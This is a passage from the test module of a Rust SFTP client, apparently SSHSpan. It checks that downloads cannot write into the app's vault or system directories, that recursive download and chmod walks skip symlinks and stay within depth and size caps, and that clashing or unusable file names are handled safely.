            break Some(format!("{:x}", hasher.finalize()));
        }
        total += n as u64;
        if total > cap {
            break None;
        }
        hasher.update(&buf[..n]);
    };
    if let Err(e) = file.close().await {
        log::debug!("[sshspan-sftp] close after comparing {path}: {e}");
    }
    Ok(digest)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Regression for the Windows verbatim-prefix guard bypass: a download
    /// target inside the app data dir - with an EXISTING parent directory -
    /// canonicalized under std to a `\\?\` path that never matched the plain
    /// app-data prefix, so the guard passed exactly where a write would
    /// succeed (vault overwrite). Both the existing-parent and
    /// not-yet-existing shapes must be rejected.
    #[test]
    fn sftp_local_path_rejects_app_data_targets() {
        use directories::ProjectDirs;
        let dir = ProjectDirs::from("org", "sshspan", "SSHSpan")
            .expect("project dirs")
            .data_dir()
            .to_path_buf();
        let _ = std::fs::create_dir_all(&dir);

        // Existing parent (the vault dir itself), non-existing file: this is
        // the exact shape that used to slip through on Windows.
        assert!(validate_sftp_local_path(
            dir.join("sshspan.db").display().to_string().as_str(),
            LocalAccess::Write
        )
        .is_err());
        // Nested non-existing subtree under the vault dir.
        assert!(validate_sftp_local_path(
            dir.join("new").join("f.txt").display().to_string().as_str(),
            LocalAccess::Write
        )
        .is_err());
        // The dir itself as the destination root (queue download shape).
        assert!(
            validate_sftp_local_path(dir.display().to_string().as_str(), LocalAccess::Write)
                .is_err()
        );
        // An existing file inside the vault dir (covers dunce on existing
        // targets).
        let probe = dir.join("sshspan-guard-test.tmp");
        std::fs::write(&probe, b"").expect("guard-test file");
        let res =
            validate_sftp_local_path(probe.display().to_string().as_str(), LocalAccess::Write);
        let _ = std::fs::remove_file(&probe);
        assert!(res.is_err());
        // Every access mode keeps the vault off-limits - including a path a
        // human approved in a dialog.
        for access in [LocalAccess::Read, LocalAccess::Basic] {
            assert!(validate_sftp_local_path(
                dir.join("sshspan.db").display().to_string().as_str(),
                access
            )
            .is_err());
        }
    }

    /// System directories stay off-limits for paths that do not exist yet.
    #[cfg(not(target_os = "windows"))]
    #[test]
    fn sftp_local_path_rejects_nonexistent_system_paths() {
        assert!(validate_sftp_local_path("/etc/sshspan-new/f.txt", LocalAccess::Write).is_err());
        assert!(validate_sftp_local_path("/home/sshspan-ok/f.txt", LocalAccess::Write).is_ok());
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn sftp_local_path_rejects_nonexistent_system_paths() {
        assert!(validate_sftp_local_path("C:\\Windows\\new\\f.txt", LocalAccess::Write).is_err());
    }

    // ─── recursive walks over a fake listing (A7-16, A6-06, A7-20) ───────────

    use russh_sftp::protocol::FileAttributes;
    use std::cell::{Cell, RefCell};
    use std::collections::HashMap;

    fn entry(name: &str, kind: EntryKind) -> ListedEntry {
        ListedEntry {
            name: name.to_string(),
            kind,
            size: 10,
            mtime: Some(1_600_000_000),
            why: None,
        }
    }

    /// directory path → its listing (an `Err` makes the folder unreadable).
    type Tree = HashMap<String, Result<Vec<ListedEntry>, String>>;

    /// A `list` closure over a canned tree, counting how often it is asked.
    fn lister<'a>(
        tree: &'a Tree,
        calls: &'a Cell<usize>,
    ) -> impl FnMut(String) -> std::future::Ready<Result<Vec<ListedEntry>, String>> + 'a {
        move |dir| {
            calls.set(calls.get() + 1);
            std::future::ready(tree.get(&dir).cloned().unwrap_or_else(|| Ok(Vec::new())))
        }
    }

    fn attrs(permissions: Option<u32>) -> FileAttributes {
        FileAttributes {
            permissions,
            ..FileAttributes::default()
        }
    }

    /// READDIR carries the entry's own `lstat` mode, so the kind can be read
    /// off the listing - no per-entry STAT, which is what made a dangling link
    /// fail the whole folder.
    #[test]
    fn entries_are_classified_from_their_listing_mode() {
        assert_eq!(
            classify_attrs(&attrs(Some(0o100644))),
            Some(EntryKind::File)
        );
        assert_eq!(classify_attrs(&attrs(Some(0o040755))), Some(EntryKind::Dir));
        assert_eq!(
            classify_attrs(&attrs(Some(0o120777))),
            Some(EntryKind::Symlink)
        );
        // FIFO, character device, socket: never read (a FIFO read blocks).
        assert_eq!(
            classify_attrs(&attrs(Some(0o010644))),
            Some(EntryKind::Other)
        );
        assert_eq!(
            classify_attrs(&attrs(Some(0o020644))),
            Some(EntryKind::Other)
        );
        assert_eq!(
            classify_attrs(&attrs(Some(0o140755))),
            Some(EntryKind::Other)
        );
        // Permission bits without any type bits say nothing: the walk asks
        // (they used to be taken for files).
        assert_eq!(classify_attrs(&attrs(Some(0o644))), None);
        // No mode at all: the listing did not say, the caller must ask.
        assert_eq!(classify_attrs(&attrs(None)), None);
    }

    #[tokio::test]
    async fn plan_download_collects_files_and_folders_below_the_picked_root() {
        let mut tree = Tree::new();
        tree.insert(
            "/srv/photos".into(),
            Ok(vec![
                entry("a.jpg", EntryKind::File),
                entry("2024", EntryKind::Dir),
                entry("empty", EntryKind::Dir),
            ]),
        );
        tree.insert(
            "/srv/photos/2024".into(),
            Ok(vec![entry("b.jpg", EntryKind::File)]),
        );
        let calls = Cell::new(0);

        let plan = plan_download("/srv/photos", "photos", lister(&tree, &calls))
            .await
            .unwrap();

        let mut files: Vec<(String, String)> = plan
            .files
            .iter()
            .map(|f| (f.remote.clone(), f.rel.join("/")))
            .collect();
        files.sort();
        assert_eq!(
            files,
            vec![
                (
                    "/srv/photos/2024/b.jpg".to_string(),
                    "photos/2024/b.jpg".to_string()
                ),
                ("/srv/photos/a.jpg".to_string(), "photos/a.jpg".to_string()),
            ]
        );
        let mut dirs: Vec<String> = plan.dirs.iter().map(|d| d.rel.join("/")).collect();
        dirs.sort();
        assert_eq!(dirs, vec!["photos", "photos/2024", "photos/empty"]);
        assert_eq!(plan.notes.total, 0, "{:?}", plan.notes);
        assert_eq!(calls.get(), 3, "each folder is listed exactly once");
    }

    /// A7-16: a dangling symlink made `sftp.metadata()` fail and aborted the
    /// whole folder, and a symlink to a directory was followed - copied a
    /// second time or looped until the server's path limit. Links are skipped
    /// and reported, never followed.
    #[tokio::test]
    async fn plan_download_skips_symlinks_without_following_them() {
        let mut tree = Tree::new();
        tree.insert(
            "/r".into(),
            Ok(vec![
                entry("real.txt", EntryKind::File),
                entry("loop", EntryKind::Symlink),
                entry("dangling", EntryKind::Symlink),
                entry("to-file", EntryKind::Symlink),
            ]),
        );
        // If `loop` were followed this would be listed (and recurse forever).
        tree.insert(
            "/r/loop".into(),
            Ok(vec![entry("loop", EntryKind::Symlink)]),
        );
        let calls = Cell::new(0);

        let plan = plan_download("/r", "r", lister(&tree, &calls))
            .await
            .unwrap();

        assert_eq!(plan.files.len(), 1);
        assert_eq!(plan.files[0].remote, "/r/real.txt");
        assert_eq!(calls.get(), 1, "a link must never be listed");
        let notes = plan.notes.into_vec().join("\n");
        for link in ["loop", "dangling", "to-file"] {
            assert!(notes.contains(link), "{link} not reported: {notes}");
        }
    }

    /// ...but the folder the user PICKED is different: if it cannot be listed
    /// there is nothing to download and nothing to show for it, so the item
    /// fails. As a mere note the expansion would still have created an empty
    /// local folder and answered `ok: true, added: 0` for it.
    #[tokio::test]
    async fn plan_download_fails_when_the_picked_root_cannot_be_listed() {
        let mut tree = Tree::new();
        tree.insert(
            "/locked".into(),
            Err("Permission denied (code 3)".to_string()),
        );
        let calls = Cell::new(0);

        let err = plan_download("/locked", "locked", lister(&tree, &calls))
            .await
            .expect_err("an unreadable picked folder must fail its item");

        assert!(
            err.contains("/locked") && err.contains("Permission denied"),
            "{err}"
        );
        assert_eq!(calls.get(), 1);
    }

    /// One unreadable folder BELOW the root is a note, not the end of the batch.
    #[tokio::test]
    async fn plan_download_survives_an_unreadable_subfolder() {
        let mut tree = Tree::new();
        tree.insert(
            "/r".into(),
            Ok(vec![
                entry("locked", EntryKind::Dir),
                entry("ok.txt", EntryKind::File),
            ]),
        );
        tree.insert(
            "/r/locked".into(),
            Err("Permission denied (code 3)".to_string()),
        );
        let calls = Cell::new(0);

        let plan = plan_download("/r", "r", lister(&tree, &calls))
            .await
            .unwrap();

        assert_eq!(plan.files.len(), 1);
        assert_eq!(plan.files[0].remote, "/r/ok.txt");
        let notes = plan.notes.into_vec().join("\n");
        assert!(
            notes.contains("/r/locked") && notes.contains("Permission denied"),
            "{notes}"
        );
    }

    /// FIFOs, sockets and devices are left alone.
    #[tokio::test]
    async fn plan_download_skips_special_files() {
        let mut tree = Tree::new();
        tree.insert(
            "/r".into(),
            Ok(vec![
                entry("pipe", EntryKind::Other),
                entry("a", EntryKind::File),
            ]),
        );
        let calls = Cell::new(0);
        let plan = plan_download("/r", "r", lister(&tree, &calls))
            .await
            .unwrap();
        assert_eq!(plan.files.len(), 1);
        assert!(plan.notes.into_vec().join("\n").contains("pipe"));
    }

    /// A6-06: depth is capped. A chain of folders 70 deep is cut off at the
    /// cap with a note instead of recursing until the server's path limit (and
    /// creating a local directory per level on the way).
    #[tokio::test]
    async fn plan_download_caps_the_depth() {
        let mut tree = Tree::new();
        let mut path = "/d".to_string();
        for _ in 0..70 {
            tree.insert(
                path.clone(),
                Ok(vec![
                    entry("f", EntryKind::File),
                    entry("n", EntryKind::Dir),
                ]),
            );
            path = format!("{path}/n");
        }
        let calls = Cell::new(0);

        let plan = plan_download("/d", "d", lister(&tree, &calls))
            .await
            .unwrap();

        assert_eq!(plan.dirs.len(), DOWNLOAD_MAX_DEPTH + 1, "root + 64 levels");
        assert_eq!(plan.files.len(), DOWNLOAD_MAX_DEPTH + 1);
        assert_eq!(calls.get(), DOWNLOAD_MAX_DEPTH + 1);
        assert!(plan.notes.into_vec().join("\n").contains("deeper"));
    }

    /// A6-06: the entry count is capped, as an ERROR (the user must download
    /// such a tree in parts) rather than a silent truncation - and the cap
    /// counts every kind of entry, links included.
    #[tokio::test]
    async fn plan_download_aborts_past_the_entry_cap() {
        for kind in [EntryKind::File, EntryKind::Symlink, EntryKind::Dir] {
            let mut tree = Tree::new();
            tree.insert(
                "/big".into(),
                Ok((0..=DOWNLOAD_MAX_ENTRIES)
                    .map(|i| entry(&format!("n{i}"), kind))
                    .collect()),
            );
            let calls = Cell::new(0);
            let err = plan_download("/big", "big", lister(&tree, &calls))
                .await
                .expect_err("one entry past the cap must abort");
            assert!(err.contains("more than 10000"), "{kind:?}: {err}");
        }
    }

    /// A hostile server answering EVERY listing with 20 more folders: the walk
    /// is exponential. It must stop after a bounded number of listings.
    #[tokio::test]
    async fn plan_download_bounds_the_work_a_hostile_tree_can_cost() {
        let calls = Cell::new(0usize);
        let list = |_dir: String| {
            calls.set(calls.get() + 1);
            std::future::ready(Ok::<_, String>(
                (0..20)
                    .map(|i| entry(&format!("d{i}"), EntryKind::Dir))
                    .collect::<Vec<_>>(),
            ))
        };

        let err = plan_download("/evil", "evil", list)
            .await
            .expect_err("an endless tree must hit a cap");

        assert!(err.contains("more than 10000"), "{err}");
        assert!(
            calls.get() <= DOWNLOAD_MAX_ENTRIES / 20 + 1,
            "{} listings",
            calls.get()
        );
    }

    /// Names that cannot be local file names are skipped, never flattened.
    #[tokio::test]
    async fn plan_download_skips_names_that_are_not_usable_locally() {
        let mut tree = Tree::new();
        tree.insert(
            "/r".into(),
            Ok(vec![
                entry("..", EntryKind::File),
                entry("a/b", EntryKind::File),
                entry("C:\\x", EntryKind::File),
                entry("CON", EntryKind::File),
                entry("", EntryKind::File),
                entry("ok.txt", EntryKind::File),
                entry("back:up", EntryKind::File),
            ]),
        );
        let calls = Cell::new(0);

        let plan = plan_download("/r", "r", lister(&tree, &calls))
            .await
            .unwrap();

        let rels: Vec<String> = plan.files.iter().map(|f| f.rel.join("/")).collect();
        assert_eq!(rels, vec!["r/ok.txt", "r/back_up"]);
        assert_eq!(plan.notes.total, 5);
    }

    // ─── the expansion against a real SFTP session ───────────────────────────

    #[cfg(unix)]
    fn download_ctx(preserve_ts: bool) -> ItemCtx {
        ItemCtx {
            session_id: "sess".to_string(),
            server_name: "srv".to_string(),
            on_exists: OnExists::Overwrite,
            preserve_ts,
            leave_out: LeaveOut::default(),
        }
    }

    /// `list_remote_dir` against the real client: links stay links (READDIR is
    /// lstat), including one whose target does not exist.
    #[cfg(unix)]
    #[tokio::test]
    async fn list_remote_dir_reports_links_as_links() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/d/f.txt", b"hello");
        fx.mkdir("/d/sub");
        fx.symlink("sub", "/d/link-to-dir");
        fx.symlink("/nowhere", "/d/dangling");

        let mut got: Vec<(String, EntryKind, u64)> = list_remote_dir(&sftp, "/d")
            .await
            .unwrap()
            .into_iter()
            .map(|e| (e.name, e.kind, e.size))
            .collect();
        got.sort_by(|a, b| a.0.cmp(&b.0));

        let kinds: Vec<(&str, EntryKind)> = got.iter().map(|(n, k, _)| (n.as_str(), *k)).collect();
        assert_eq!(
            kinds,
            vec![
                ("dangling", EntryKind::Symlink),
                ("f.txt", EntryKind::File),
                ("link-to-dir", EntryKind::Symlink),
                ("sub", EntryKind::Dir),
            ]
        );
        assert_eq!(got[1].2, 5, "file size comes from the listing");
    }

    /// The whole expansion over a real tree containing a loop link, a dangling
    /// link and a link that points OUT of the tree: only the real files are
    /// queued, the folder structure (empty folders included) is created
    /// locally, and everything skipped is reported.
    #[cfg(unix)]
    #[tokio::test]
    async fn expand_download_skips_links_and_builds_the_local_tree() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/pics/a.jpg", b"A");
        fx.write("/pics/sub/b.jpg", b"BB");
        fx.mkdir("/pics/empty");
        fx.symlink(".", "/pics/loop");
        fx.symlink("/nowhere", "/pics/dangling");
        fx.write("/outside/secret.txt", b"nope");
        fx.symlink("../outside", "/pics/out");
        let local = LocalDir::new();
        let root = std::fs::canonicalize(&local.0).unwrap();

        let expanded = expand_download(&sftp, "/pics", &root, &download_ctx(true))
            .await
            .expect("a dangling link must not fail the folder");

        let mut remotes: Vec<&str> = expanded
            .items
            .iter()
            .map(|i| i.remote_path.as_str())
            .collect();
        remotes.sort();
        assert_eq!(remotes, vec!["/pics/a.jpg", "/pics/sub/b.jpg"]);
        let locals: Vec<PathBuf> = expanded
            .items
            .iter()
            .map(|i| PathBuf::from(&i.local_path))
            .collect();
        assert!(locals.contains(&root.join("pics").join("a.jpg")));
        assert!(locals.contains(&root.join("pics").join("sub").join("b.jpg")));
        // Folders exist (the empty one too); files are the queue's job.
        assert!(root.join("pics").join("sub").is_dir());
        assert!(root.join("pics").join("empty").is_dir());
        assert!(!root.join("pics").join("loop").exists());
        assert!(!root.join("pics").join("out").exists());
        assert!(!root.join("pics").join("a.jpg").exists());
        // Honoured for downloads now (A7-36), and the answer is threaded.
        assert!(expanded
            .items
            .iter()
            .all(|i| i.preserve_ts == Some(true) && i.on_exists == OnExists::Overwrite));
        let notes = expanded.notes.into_vec().join("\n");
        for skipped in ["loop", "dangling", "out"] {
            assert!(notes.contains(skipped), "{skipped} not reported: {notes}");
        }
    }

    /// A walk that fails (cap) must leave nothing behind on disk: directories
    /// are only created after the whole walk succeeded.
    #[cfg(unix)]
    #[tokio::test]
    async fn expand_download_creates_nothing_when_the_walk_aborts() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        for i in 0..=DOWNLOAD_MAX_ENTRIES {
            std::fs::create_dir_all(fx.path("/huge")).unwrap();
            std::fs::write(fx.path(&format!("/huge/f{i}")), b"").unwrap();
        }
        fx.mkdir("/huge/sub");
        let local = LocalDir::new();
        let root = std::fs::canonicalize(&local.0).unwrap();

        let err = expand_download(&sftp, "/huge", &root, &download_ctx(false))
            .await
            .err()
            .expect("over the cap");

        assert!(err.contains("more than 10000"), "{err}");
        assert!(
            std::fs::read_dir(&root).unwrap().next().is_none(),
            "no directory may be created by a failed walk"
        );
    }

    /// The real-session version of the same rule: an unreadable PICKED folder
    /// fails the item and leaves no empty folder behind, while an unreadable
    /// folder BELOW it only costs a note.
    #[cfg(unix)]
    #[tokio::test]
    async fn expand_download_of_an_unreadable_picked_folder_fails_and_creates_nothing() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/locked/secret.txt", b"x");
        fx.knobs.lock().unwrap().unlistable.push("/locked".into());
        let local = LocalDir::new();
        let root = std::fs::canonicalize(&local.0).unwrap();

        let err = expand_download(&sftp, "/locked", &root, &download_ctx(false))
            .await
            .err()
            .expect("an unreadable picked folder must fail");

        assert!(
            err.contains("/locked") && err.contains("Permission denied"),
            "{err}"
        );
        assert!(
            std::fs::read_dir(&root).unwrap().next().is_none(),
            "no empty local folder may be created for it"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn expand_download_goes_on_past_an_unreadable_subfolder() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/d/ok.txt", b"1");
        fx.write("/d/locked/hidden.txt", b"2");
        fx.knobs.lock().unwrap().unlistable.push("/d/locked".into());
        let local = LocalDir::new();
        let root = std::fs::canonicalize(&local.0).unwrap();

        let expanded = expand_download(&sftp, "/d", &root, &download_ctx(false))
            .await
            .expect("a subfolder that cannot be listed is not fatal");

        let remotes: Vec<&str> = expanded
            .items
            .iter()
            .map(|i| i.remote_path.as_str())
            .collect();
        assert_eq!(remotes, vec!["/d/ok.txt"]);
        let notes = expanded.notes.into_vec().join("\n");
        assert!(
            notes.contains("/d/locked") && notes.contains("Permission denied"),
            "{notes}"
        );
    }

    /// The root the user picked may itself be a link (they chose it): it is
    /// followed, while links BELOW it are not.
    #[cfg(unix)]
    #[tokio::test]
    async fn expand_download_follows_only_the_link_the_user_picked() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/real/x.txt", b"x");
        fx.symlink("real", "/picked");
        fx.symlink("real", "/real/inner-link");
        let local = LocalDir::new();
        let root = std::fs::canonicalize(&local.0).unwrap();

        let expanded = expand_download(&sftp, "/picked", &root, &download_ctx(false))
            .await
            .unwrap();

        let remotes: Vec<&str> = expanded
            .items
            .iter()
            .map(|i| i.remote_path.as_str())
            .collect();
        assert_eq!(remotes, vec!["/picked/x.txt"]);
        assert!(root.join("picked").is_dir());
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn expand_download_single_file_threads_preserve_ts() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/a.txt", b"abc");
        let local = LocalDir::new();
        let root = std::fs::canonicalize(&local.0).unwrap();

        let expanded = expand_download(&sftp, "/a.txt", &root, &download_ctx(true))
            .await
            .unwrap();

        assert_eq!(expanded.items.len(), 1);
        assert_eq!(
            expanded.items[0].local_path,
            root.join("a.txt").display().to_string()
        );
        assert_eq!(expanded.items[0].size, 3);
        assert_eq!(expanded.items[0].preserve_ts, Some(true));
    }

    /// Only the root is `stat`ed, so a root that does not exist is still an
    /// error for the batch (there is nothing to download at all).
    #[cfg(unix)]
    #[tokio::test]
    async fn expand_download_of_a_missing_root_is_an_error() {
        let (sftp, _fx) = crate::sftp::testkit::serve().await;
        let local = LocalDir::new();
        let root = std::fs::canonicalize(&local.0).unwrap();
        let err = expand_download(&sftp, "/nope", &root, &download_ctx(false))
            .await
            .err()
            .expect("missing root");
        assert!(err.starts_with("stat /nope"), "{err}");
    }

    // ─── one local name per download (A7-57) ─────────────────────────────────

    fn dl(local: &str) -> QueuedItem {
        QueuedItem {
            kind: JobKind::Download,
            session_id: "s".into(),
            server_name: "n".into(),
            local_path: local.into(),
            remote_path: "/r".into(),
            size: 1,
            target: None,
            on_exists: OnExists::Ask,
            agreed: None,
            preserve_ts: None,
        }
    }

    fn locals(items: &[QueuedItem]) -> Vec<&str> {
        items.iter().map(|i| i.local_path.as_str()).collect()
    }

    /// `name` in a download folder, spelled the way a batch spells its jobs'
    /// paths: the canonical destination joined with the names by `Path::join`,
    /// so with `\` on Windows - the way the renamed paths are joined too. A
    /// `/d/a` input would put `/` before `a` and `\` before `a (1)` there,
    /// two spellings of one file that a batch never produces.
    fn in_d(name: &str) -> String {
        let d = if cfg!(windows) { r"C:\d" } else { "/d" };
        std::path::Path::new(d).join(name).display().to_string()
    }

    /// The paths of `names` in the folder of [`in_d`].
    fn all_in_d<const N: usize>(names: [&str; N]) -> Vec<String> {
        names.into_iter().map(in_d).collect()
    }

    /// Download jobs for `names` in the folder of [`in_d`].
    fn dls_in_d<const N: usize>(names: [&str; N]) -> Vec<QueuedItem> {
        names.into_iter().map(|name| dl(&in_d(name))).collect()
    }

    /// `back:up` and `back_up` both sanitize to `back_up`: two jobs, one partial
    /// file.
    #[test]
    fn colliding_sanitized_names_get_a_numbered_local_name() {
        // The premise: two DIFFERENT remote names with one local name. (`a:b`
        // would not do: a letter followed by a colon reads as a drive letter and
        // is rejected outright.)
        assert_eq!(sanitize_remote_name("back:up"), Some("back_up".to_string()));
        assert_eq!(sanitize_remote_name("back_up"), Some("back_up".to_string()));
        let mut items = dls_in_d(["back_up", "back_up", "c"]);
        let notes = dedupe_local_targets(&mut items);
        assert_eq!(locals(&items), all_in_d(["back_up", "back_up (1)", "c"]));
        assert_eq!(notes.len(), 1);
        assert!(notes[0].contains(&in_d("back_up (1)")), "{notes:?}");
        // The settings do not say what becomes of a file that has the other name already. But
        // "Rename" and "Skip" replace none, and do not ask.
        for (choice, second) in [
            (OnExists::Overwrite, OnExists::Ask),
            (OnExists::Newer, OnExists::Ask),
            (OnExists::Rename, OnExists::Rename),
            (OnExists::Skip, OnExists::Skip),
        ] {
            let mut items = dls_in_d(["back_up", "back_up"]);
            for item in &mut items {
                item.on_exists = choice;
            }
            dedupe_local_targets(&mut items);
            assert_eq!([items[0].on_exists, items[1].on_exists], [choice, second]);
        }
    }

    /// The words that the page may answer with. An unknown one replaces nothing. Whether a
    /// file is a link says the question, and not the page.
    #[test]
    fn an_answer_is_one_of_six_words() {
        for (word, choice) in [
            ("overwrite", OnExists::Overwrite),
            ("newer", OnExists::Newer),
            ("sizeDiffers", OnExists::SizeDiffers),
            ("newerOrSize", OnExists::NewerOrSize),
            ("rename", OnExists::Rename),
            ("skip", OnExists::Skip),
        ] {
            assert_eq!(answer_word(word), Ok(choice));
        }
        for word in ["", "ask", "overwriteLink", "Overwrite", "resume", " skip"] {
            assert!(answer_word(word).is_err(), "{word:?}");
        }
    }

    /// README / readme are ONE file on a case-insensitive disk, and "the
    /// destination is case-sensitive" cannot be assumed on any platform: a
    /// Linux download folder can sit on exFAT, NTFS or an SMB share, and
    /// macOS volumes are case-insensitive by default. So case is folded
    /// everywhere. On a genuinely case-sensitive disk that renames one of two
    /// distinct files to `readme (1)` - a visible, reported cost - where the
    /// alternative is silently losing one of them.
    #[test]
    fn case_only_collisions_are_renamed_on_every_platform() {
        let mut items = dls_in_d(["README", "readme", "ReadMe"]);
        let notes = dedupe_local_targets(&mut items);
        assert_eq!(
            locals(&items),
            all_in_d(["README", "readme (1)", "ReadMe (2)"])
        );
        assert_eq!(notes.len(), 2);
        // The numbered name is itself compared case-insensitively.
        let mut clash = dls_in_d(["a", "A (1)", "A"]);
        dedupe_local_targets(&mut clash);
        assert_eq!(locals(&clash), all_in_d(["a", "A (1)", "A (2)"]));
    }

    #[test]
    fn numbering_keeps_the_extension_and_handles_dotfiles_and_taken_numbers() {
        let mut items = dls_in_d(["x.tar.gz", "x.tar.gz"]);
        dedupe_local_targets(&mut items);
        assert_eq!(locals(&items), all_in_d(["x.tar.gz", "x.tar (1).gz"]));

        let mut dot = dls_in_d([".bashrc", ".bashrc"]);
        dedupe_local_targets(&mut dot);
        assert_eq!(locals(&dot), all_in_d([".bashrc", ".bashrc (1)"]));

        // `a (1)` is already taken by another job of the batch.
        let mut taken = dls_in_d(["a", "a (1)", "a"]);
        dedupe_local_targets(&mut taken);
        assert_eq!(locals(&taken), all_in_d(["a", "a (1)", "a (2)"]));
    }

    /// Only downloads write a local file; uploads and server copies are left
    /// exactly as they are.
    #[test]
    fn collision_guard_only_touches_downloads() {
        let mut up = dl("/d/a");
        up.kind = JobKind::Upload;
        let mut copy_a = dl("");
        copy_a.kind = JobKind::ServerCopy;
        let mut copy_b = dl("");
        copy_b.kind = JobKind::ServerCopy;
        let mut items = vec![up, dl("/d/a"), copy_a, copy_b];
        let notes = dedupe_local_targets(&mut items);
        assert!(notes.is_empty());
        assert_eq!(locals(&items), vec!["/d/a", "/d/a", "", ""]);
    }

    // ─── recursive chmod (A7-20) ─────────────────────────────────────────────

    /// A `chmod_walk` over a canned tree, recording every list/apply call in
    /// order; `refuse` makes `apply` fail for those paths.
    async fn run_chmod(
        tree: &Tree,
        refuse: &[&str],
        apply_files: bool,
        apply_dirs: bool,
    ) -> (ChmodOutcome, Vec<String>) {
        let log: RefCell<Vec<String>> = RefCell::new(Vec::new());
        let outcome = chmod_walk(
            "/t",
            "/t",
            |dir: String| {
                log.borrow_mut().push(format!("list {dir}"));
                std::future::ready(tree.get(&dir).cloned().unwrap_or_else(|| Ok(Vec::new())))
            },
            |path: String, _kind: EntryKind| {
                log.borrow_mut().push(format!("apply {path}"));
                std::future::ready(if refuse.contains(&path.as_str()) {
                    Err(format!("{path}: Permission denied"))
                } else {
                    Ok(())
                })
            },
            |_dir: String, _real: String| std::future::ready(Ok(())),
            apply_files,
            apply_dirs,
        )
        .await;
        (outcome, log.into_inner())
    }

    fn chmod_tree_fixture() -> Tree {
        let mut tree = Tree::new();
        tree.insert(
            "/t".into(),
            Ok(vec![
                entry("f", EntryKind::File),
                entry("d", EntryKind::Dir),
                entry("storage", EntryKind::Symlink),
                entry("ln", EntryKind::Symlink),
            ]),
        );
        tree.insert("/t/d".into(), Ok(vec![entry("g", EntryKind::File)]));
        tree
    }

    /// A7-20: SETSTAT follows a symlink, so chmod'ing one changed its TARGET -
    /// a `storage -> ../shared/storage` link received a file mode and the
    /// shared directory lost its search bit. Links are skipped (as GNU
    /// `chmod -R` does) and counted.
    #[tokio::test]
    async fn chmod_walk_skips_symlinks() {
        let (outcome, log) = run_chmod(&chmod_tree_fixture(), &[], true, true).await;

        let mut applied: Vec<&str> = log
            .iter()
            .filter_map(|l| l.strip_prefix("apply "))
            .collect();
        applied.sort();
        assert_eq!(applied, vec!["/t/d", "/t/d/g", "/t/f"]);
        assert_eq!(outcome.changed, 3);
        assert_eq!(outcome.skipped_links, 2);
        assert_eq!(outcome.failed.total, 0);
    }

    /// The first refused entry used to stop the whole walk (`?`), leaving a
    /// half-applied tree and no account of it.
    #[tokio::test]
    async fn chmod_walk_keeps_going_after_a_refused_entry() {
        let (outcome, log) = run_chmod(&chmod_tree_fixture(), &["/t/f"], true, true).await;

        assert_eq!(outcome.changed, 2, "d and d/g still changed");
        assert_eq!(outcome.failed.total, 1);
        assert_eq!(outcome.failed.items, vec!["/t/f: Permission denied"]);
        assert!(log.contains(&"apply /t/d/g".to_string()));
    }

    /// A folder that cannot be listed is a recorded failure, not an abort.
    #[tokio::test]
    async fn chmod_walk_records_an_unlistable_folder_and_continues() {
        let mut tree = chmod_tree_fixture();
        tree.insert("/t/d".into(), Err("Permission denied (code 3)".to_string()));

        let (outcome, _) = run_chmod(&tree, &[], true, true).await;

        assert_eq!(outcome.changed, 2, "f and d (listing d failed)");
        assert_eq!(outcome.failed.total, 1);
        assert!(outcome.failed.items[0].contains("/t/d"));
    }

    #[tokio::test]
    async fn chmod_walk_honours_files_only_and_dirs_only() {
        let (files_only, log) = run_chmod(&chmod_tree_fixture(), &[], true, false).await;
        let applied: Vec<&str> = log
            .iter()
            .filter_map(|l| l.strip_prefix("apply "))
            .collect();
        assert!(!applied.contains(&"/t/d"), "directories untouched");
        assert!(applied.contains(&"/t/d/g"), "but still descended into");
        assert_eq!(files_only.changed, 2);

        let (dirs_only, log) = run_chmod(&chmod_tree_fixture(), &[], false, true).await;
        let applied: Vec<&str> = log
            .iter()
            .filter_map(|l| l.strip_prefix("apply "))
            .collect();
        assert_eq!(applied, vec!["/t/d"]);
        assert_eq!(dirs_only.changed, 1);
    }

    /// Parent before children, so a directory made searchable is searchable by
    /// the time the walk lists it.
    #[tokio::test]
    async fn chmod_walk_applies_to_a_folder_before_listing_it() {
        let (_, log) = run_chmod(&chmod_tree_fixture(), &[], true, true).await;
        let apply = log.iter().position(|l| l == "apply /t/d").unwrap();
        let list = log.iter().position(|l| l == "list /t/d").unwrap();
        assert!(apply < list, "{log:?}");
    }

    #[tokio::test]
    async fn chmod_walk_is_bounded_in_depth() {
        let mut tree = Tree::new();
        let mut path = "/t".to_string();
        for _ in 0..(CHMOD_MAX_DEPTH + 10) {
            tree.insert(path.clone(), Ok(vec![entry("n", EntryKind::Dir)]));
            path = format!("{path}/n");
        }
        let (outcome, log) = run_chmod(&tree, &[], true, true).await;
        assert_eq!(outcome.changed as usize, CHMOD_MAX_DEPTH);
        assert!(log.len() < 2 * CHMOD_MAX_DEPTH + 4);
        assert!(outcome.failed.total >= 1, "the cut-off is reported");
    }

    /// Against a real server: the symlinked directory outside the tree keeps
    /// its mode (the bug changed it), real entries change.
    #[cfg(unix)]
    #[tokio::test]
    async fn chmod_walk_leaves_a_symlink_target_outside_the_tree_alone() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/t/f", b"x");
        fx.mkdir("/t/d");
        fx.mkdir("/shared/storage");
        fx.symlink("../shared/storage", "/t/storage");
        let before = fx.mode("/shared/storage");
        let sftp_ref: &crate::sftp::session::SftpSession = &sftp;

        let outcome = chmod_walk(
            "/t",
            "/t",
            |dir| async move { list_remote_dir(sftp_ref, &dir).await },
            |p, _| async move { chmod_one(sftp_ref, &p, 0o600).await },
            |dir, real| async move { still_resolves_to(sftp_ref, &dir, &real).await },
            true,
            true,
        )
        .await;

        assert_eq!(
            fx.mode("/shared/storage"),
            before,
            "link target was chmod'ed"
        );
        assert_eq!(fx.mode("/t/f"), 0o600);
        assert_eq!(fx.mode("/t/d"), 0o600);
        assert_eq!(outcome.skipped_links, 1);
        assert_eq!(outcome.failed.total, 0);
    }

    // ─── Chmod on a server that does not report file types ─────────────

    #[cfg(unix)]
